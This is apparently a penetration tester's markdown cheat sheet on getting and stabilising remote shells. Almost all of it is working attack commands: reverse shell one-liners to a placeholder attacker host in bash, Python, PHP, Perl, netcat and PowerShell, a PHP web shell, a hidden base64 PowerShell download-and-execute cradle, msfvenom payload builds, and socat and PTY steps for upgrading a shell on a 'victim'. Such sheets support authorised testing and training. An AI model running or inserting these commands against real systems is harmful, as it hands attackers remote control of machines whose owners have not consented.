
## 🐚 Shells & Upgrades

> [!ABSTRACT]
> **SHELL FLOW**
> Get a shell → stabilize it → confirm identity/context → continue enumeration.
>


### [ ] Reverse Shell One-Liners

> [!EXAMPLE]
> **Reverse Shell One-Liners**
>
```
# ── Linux ─────────────────────────────────────────────────────
# Bash:
bash -i >& /dev/tcp/<LHOST>/4444 0>&1
/bin/bash -i >& /dev/tcp/<LHOST>/4444 0>&1

# Bash URL encoded (for injection in URLs):
bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F<LHOST>%2F4444%200%3E%261%22

# Python:
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<LHOST>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# PHP (webshell):
<?php system($_GET["cmd"]); ?>

# PHP reverse:
php -r '$sock=fsockopen("<LHOST>",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Perl:
perl -e 'use Socket;$i="<LHOST>";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# Netcat with -e:
nc -e /bin/sh <LHOST> 4444
# Netcat no -e (mkfifo):
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <LHOST> 4444 >/tmp/f

# ── Windows ───────────────────────────────────────────────────
# PowerShell base64:
# Generate on attacker:
python3 -c "
import base64
cmd = 'IEX(New-Object Net.WebClient).DownloadString(\"http://<LHOST>/shell.ps1\")'
b64 = base64.b64encode(cmd.encode('utf-16-le')).decode()
print('powershell -nop -w hidden -enc ' + b64)
"
# PowerShell one-liner:
powershell -nop -w hidden -c "\$c=New-Object Net.Sockets.TCPClient('<LHOST>',4444);\$s=\$c.GetStream();[byte[]]\$b=0..65535|%{0};while((\$i=\$s.Read(\$b,0,\$b.Length))-ne 0){;\$d=(New-Object Text.ASCIIEncoding).GetString(\$b,0,\$i);\$sb=(iex \$d 2>&1|Out-String);\$sb2=\$sb+'PS '+(pwd).Path+'> ';\$rb=[text.encoding]::ASCII.GetBytes(\$sb2);\$s.Write(\$rb,0,\$rb.Length)}"

# Msfvenom payloads:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=4444 -f aspx -o shell.aspx
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=4444 -f raw -o shell.jsp
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=4444 -f war -o shell.war

```


### [ ] Shell Upgrade (Linux — TTY)

> [!EXAMPLE]
> **Shell Upgrade (Linux — TTY)**
>
```
# Method 1: Python PTY (most reliable)
python3 -c 'import pty; pty.spawn("/bin/bash")'
# OR python2:
python -c 'import pty; pty.spawn("/bin/bash")'
# Then:
Ctrl+Z                              # background the shell
stty raw -echo; fg                  # raw mode, bring back
# Press Enter (or type 'reset' if garbled)
export TERM=xterm
export SHELL=/bin/bash
stty rows 48 columns 190            # match your terminal exactly
# Check your terminal: stty size

# Method 2: Script
script /dev/null -c bash
# Then: Ctrl+Z → stty raw -echo; fg → export TERM=xterm

# Method 3: Socat (best quality, needs socat on victim)
# Attacker:
socat file:`tty`,raw,echo=0 tcp-listen:4444
# Victim (download socat first):
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<LHOST>:4444

```


---

